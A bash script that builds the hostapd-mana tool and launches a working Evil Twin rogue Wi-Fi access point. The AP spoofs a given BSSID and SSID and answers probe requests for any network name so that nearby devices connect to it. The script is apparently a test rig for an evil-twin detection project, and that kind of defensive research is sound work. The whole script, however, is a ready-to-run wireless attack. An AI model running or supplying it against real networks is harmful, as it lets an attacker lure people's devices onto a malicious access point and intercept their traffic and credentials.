#!/bin/bash
# Evil Twin with hostapd-mana: hostapd's own beacon timing, but it answers probes for any network name.
set -euo pipefail

EVIL_BSSID=${1:-7c:c3:a1:a8:0b:60}
SSID=${2:-Iliadis}
WIFI_IFACE="${WIFI_IFACE:-wlan0}"
MANA_COMMIT=d8d9e2127e88957302ccf4dd89d90842b8251fc7 # pinned, so every run uses the same code
SRC=/root/hostapd-mana
BIN="$SRC/hostapd/hostapd"
CONF=/root/Evil-Twin-Detector/hostapd_mana.conf
export DEBIAN_FRONTEND=noninteractive

if [ ! -x "$BIN" ]; then
    echo "[*] Building hostapd-mana $MANA_COMMIT (once per node)..."
    apt-get update >/dev/null 2>&1
    apt-get install -yq build-essential pkg-config git libnl-3-dev libnl-genl-3-dev libssl-dev >/dev/null 2>&1
    rm -rf "$SRC"
    git clone -q https://github.com/sensepost/hostapd-mana "$SRC"
    git -C "$SRC" checkout -q "$MANA_COMMIT"
    cp "$SRC/hostapd/defconfig" "$SRC/hostapd/.config"
    make -C "$SRC/hostapd" -j"$(nproc)" >/root/hostapd_mana_build.log 2>&1 \
        || { echo "[-] Build failed:"; tail -20 /root/hostapd_mana_build.log; exit 1; }
fi

echo "[*] Tearing down interfaces..."
killall hostapd airbase-ng wpa_supplicant 2>/dev/null || true
rfkill unblock all 2>/dev/null || true
ifconfig "$WIFI_IFACE" down || true

echo "[*] Resetting kernel drivers..."
rmmod ath9k 2>/dev/null || true
modprobe ath9k
sleep 2
ifconfig "$WIFI_IFACE" 192.168.1.1 up

# enable_mana=1: answer probe requests for any name; mana_loud=0: only to the device that asked.
printf 'interface=%s\ndriver=nl80211\nssid=%s\nhw_mode=g\nchannel=6\nbssid=%s\nenable_mana=1\nmana_loud=0\n' \
    "$WIFI_IFACE" "$SSID" "$EVIL_BSSID" > "$CONF"
"$BIN" -B "$CONF"
sleep 2
pgrep -x hostapd >/dev/null || { echo "[-] hostapd-mana did not stay running."; exit 1; }
echo "[+] hostapd-mana Evil Twin is broadcasting as $EVIL_BSSID."
